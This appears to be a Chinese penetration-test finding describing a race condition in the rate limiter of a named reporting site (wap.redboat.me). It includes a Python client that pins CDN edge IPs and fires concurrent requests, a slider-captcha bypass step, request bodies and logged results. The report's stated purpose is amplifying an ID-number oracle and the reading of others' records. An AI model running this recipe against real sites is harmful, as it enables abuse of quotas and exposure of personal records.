# 限速计数「读 → 判 → 写」非原子：同一 CDN 节点冷桶并发突破配额

## 0) 与既有条目的关系（先读，别当重复）

| 条目 | 维度 | 机制 |
|---|---|---|
| `redboat-reports-ratelimit-per-cdn-edge-bucket-amplify`（kb id 29446） | 空间 | 桶键 = 「CDN 边缘节点 × 窗口」各自独立；**串行**轮换节点把单窗口从 8 抬到 8×N |
| **本条** | 时间 | 同一节点、同一时刻，**预建连接 + Barrier 同刻开火**，N 条请求都读到同一个旧计数再各自写回 → 单批即超名义 capacity；lookup 桶还能观察到计数「回满」 |

两者可叠加：单窗口可用次数 ≈（名义 limit + 单批越界量）× 已登记节点数。本条不是新入口，只是把同一批 oracle 的速率再放大 1.1~1.3 倍。

## 1) 目标形态与配额基线

| 接口 | 名义配额（X-RateLimit-Limit） | 冷桶并发实测 |
|---|---|---|
| `POST /api/reports` | 8 | **9 并发 → 9×200，零 429** |
| `POST /api/reports/lookup` | 15 | **20 并发 → 20×200，零 429**，随后串行 2 发 rem=14/13（回满） |

限速响应头：`X-RateLimit-Limit` / `X-RateLimit-Remaining` / `X-RateLimit-Reset` / `Retry-After`。

## 2) 前置条件（缺一不可）

1. **过滑块拿「已验证但未登录」会话**（详见 `browser-verification-slider-linear-trace-session-bypass`）：`GET /` 取页面内嵌 `data-challenge` 与 `<meta name="csrf-token">` → 26 点线性 trace `POST /browser-verification/verify {"id":<challenge>,"duration":1000,"trace":[{"x":0,"t":0},...]}` → 200 `{"verified":true}`（约 17B）→ 再 `GET /` 得真实报备页（约 19372B）。
2. **会话跨节点共享**：`XSRF-TOKEN` + `-session` cookie 与已验证状态在任意边缘节点都有效。
3. **能钉死单一 CDN 边缘节点**：`http.client.HTTPSConnection` 覆盖 `connect()`，`ssl.wrap_socket(raw, server_hostname="wap.redboat.me")`；`Host`/SNI 固定真实域名；**全程禁用一切代理**。
4. **该节点上该桶是冷的**（本窗口未使用过）。判法：先发 1 条基线，`/api/reports` 应得 `Remaining: 7`、lookup 应得 `14`。
5. 每条写请求带 `X-CSRF-TOKEN: <页面 meta csrf-token>`（注意：本接口吃 `X-CSRF-TOKEN`，不是 cookie 版 `X-XSRF-TOKEN`）。

## 3) 复现骨架（按此结构自写最小 HTTP 客户端）

```python
import http.client, socket, ssl, threading, json, uuid, time

HOST = "wap.redboat.me"

class Pinned(http.client.HTTPSConnection):
    """把连接钉死到指定边缘 IP，SNI/Host 保持真实域名。"""
    def __init__(self, ip, timeout=12):
        super().__init__(HOST, 443, timeout=timeout)
        self._ip = ip
        self._ctx = ssl.create_default_context()
        self._ctx.check_hostname = False
        self._ctx.verify_mode = ssl.CERT_NONE      # 仅为绑定 SNI；证书校验非必要

    def connect(self):
        raw = socket.create_connection((self._ip, self.port), self.timeout)
        self.sock = self._ctx.wrap_socket(raw, server_hostname=HOST)

# 1) 基线：确认冷桶
#    POST /api/reports -> 期望 200 + X-RateLimit-Remaining: 7

# 2) 预建 N 条连接（先握手，不在发送时才建）
conns = [Pinned(EDGE_IP) for _ in range(9)]
barrier = threading.Barrier(9)
results = []

def fire(c, body):
    barrier.wait()                                  # 同刻起跑
    c.request("POST", "/api/reports", body=json.dumps(body, ensure_ascii=False), headers={
        "Host": HOST,
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        "Content-Type": "application/json",
        "X-CSRF-TOKEN": CSRF,
        "Cookie": COOKIE,
        "Connection": "close",
    })
    r = c.getresponse()
    results.append((r.status, dict(r.getheaders()).get("X-RateLimit-Remaining"), r.read()))

# 3) 每条用不同 uuid4 request_key + 不同且 GB11643 校验位合法的测试身份证号
```

最小合法 body（`/api/reports`）：

```json
{
  "request_key": "<uuid4>",
  "name": "测试甲乙",
  "identity_number": "3201021990010110xx",
  "phone": "13800000000",
  "province": "北京市", "city": "北京市", "district": "东城区",
  "projects": ["其他"], "other_project": "zz-race",
  "team_count": "0",
  "consent": true
}
```

lookup body（`/api/reports/lookup`）：

```json
{"mode": "reference", "reference": "78808863"}
```

## 4) 判据（三条，缺一不可）

1. **同批 200 数 > 名义 limit，且零 429**。
   - `/api/reports` 冷桶 9 并发 → 9×200，`X-RateLimit-Limit: 8`；
   - lookup 冷桶 20 并发 → 20×200，`X-RateLimit-Limit: 15`。
2. **Remaining 出现单计数器不可能产生的序列**。
   - reports 实测：`2,2,0,0,2,2,2,2,0`（6 条读到同一个旧值再各自 +1）；
   - lookup 实测：`3,0,0,6,11,5,0,0,0,8,2,9,5,1,0,11,8,10,1,0`（7 次 0、2 次 11）。
3. **lookup 桶「回满」**：20 发之后再串行 2 发，仍是 `200 / rem=14`、`200 / rem=13` —— 计数未落地或被覆盖写，桶不但没空反而回满。

## 5) 阴性对照（必做，排除「本接口根本没限速」的替代解释）

同一 `identity_number` + 两个不同 `request_key`，两条预建连接 Barrier 同刻 POST `/api/reports`，重复 3 轮（每轮换新身份证号）：

- 期望 **3/3 轮都是「恰好一条 200 + 一条 409」**，零双写（实测 reference 分别为 68497432 / 16179815 / 78761849，queue_number 连续 15970–15978）。
- 且 409 分支同样消耗 `/api/reports` 配额（Remaining 递减）。
- 结论：DB 层写路径/唯一约束是原子串行的，**缺口只在限速中间件的「读计数 → 判定 → 写计数」三步**。

## 6) 失败/误判常见原因

- **走了平台 mitm 或本机 HTTP 代理** → 出口被统一、并发被串行化、响应头被改写 → 全阴性假结论。必须自定义 `connect()` 或 `--noproxy '*'`。
- **边发边建连**（没有预建 TLS）→ DNS/TLS 抖动把请求拉开几十毫秒，计数早已落盘，只得到 429。
- **桶不冷**（本窗口该节点已使用过）→ 首发即 429，误判「不可越界」。先做基线 Remaining 检查，或换一个本意图从未用过的节点。
- **`requests.Session` 连接池大小受限** → 实际串行，观察不到同刻效果。用裸 `http.client` + 手工预建。
- **Barrier 只同步线程创建**：`barrier.wait()` 必须放在 `request()` 之前紧邻位置。
- **`request_key` 用 32 位 hex** → 422，不消耗桶也拿不到判据；必须 `uuid.uuid4()`。
- **身份证校验位不合法** → 422。
- **challenge 一次性**，复放 verify 会 4xx，每次重新 `GET /`。

## 7) 实测记录（2026-11-13 13:20–13:33 UTC）

环境：Linux 跳板机 python3 `http.client` 自定义 `connect` 钉死边缘 IP、SNI/Host 固定、禁用一切代理；工具为自写最小客户端（无现成工具可做「预建连接 + Barrier + 逐条刻 Remaining」组合）。产物 `race_log.jsonl` 共 76 条，逐条含 node/code/len/md5/Remaining/limit/耗时/send 时间戳。

**前置会话**：节点 154.12.34.105 `GET /` → 200/1710 滑块页 → `POST /browser-verification/verify` → 200/17B `{"verified":true}` → `GET /` → 200/19372 报备页；同一 jar 在 5 个边缘节点均 200/19372。

**核心证据 1 · `/api/reports` 冷桶 9 并发（节点 154.12.34.224，本意图从未用过，send_spread=2.4ms）**

```
#00 200 rem=2 reference=33002839      #01 200 rem=2 reference=22997206
#02 200 rem=0 reference=60476674      #03 200 rem=0 reference=97569355
#04 200 rem=2 reference=85994313      #05 200 rem=2 reference=22103460
#06 200 rem=2 reference=26935206      #07 200 rem=2 reference=79424338
#08 200 rem=0 reference=38239627
→ 200×9 / 429×0 / 409×0，X-RateLimit-Limit: 8
```

回读（节点 154.12.34.211）：`33002839 → 200/302B rem=14`、`38239627 → 200/302B rem=13`，两条记录真实落库。

**核心证据 2 · `/api/reports/lookup` 冷桶 20 并发（节点 154.201.88.248，真冷桶，send_spread=6.1ms）**

```
→ 200×20 / 429×0
Remaining: 3,0,0,6,11,5,0,0,0,8,2,9,5,1,0,11,8,10,1,0
随后串行 2 发：200 rem=14、200 rem=13（回满）
```

对照节点 154.12.34.224（同形态，但非冷桶）：基线 200/rem=14 → 15 并发全部 200（rem 3,3,8,5,5,13,0,9,0,0,1,6,7,9,12）→ 紧接着 5 条并发全部 429 rem=0 → 再串行又恢复 rem=14。

## 8) 影响与定级

- `/api/reports`：8/窗 → 单节点单批 9 次成功；配合「每边缘节点独立计数」（≥5 节点，kb 29446）→ ≥45 次/窗，放大「身份证号是否已报备」存在性 oracle（kb 29192 / finding 3630）。
- `/api/reports/lookup`：15/窗 → 单节点单批 ≥20 次成功且计数可回满、可持续；配合 ≥5 节点 → 单窗口 ≥100 次读记录，放大「8 位 reference 读取他人报备记录（含未掩码 queue_position/projects/team_count）」（kb 29274 / finding 135082）。
- 不解除任何鉴权、不产生新入口、不直接泄露 PII，故定 medium。

## 9) 证伪条件

在同一节点**冷桶**上用预建连接 + Barrier 并发 9 条 `POST /api/reports` 出现 ≥1 条 429，或并发 20 条 lookup 出现 ≥1 条 429（且不是紧随前一批），则「计数非原子/可突破」不成立。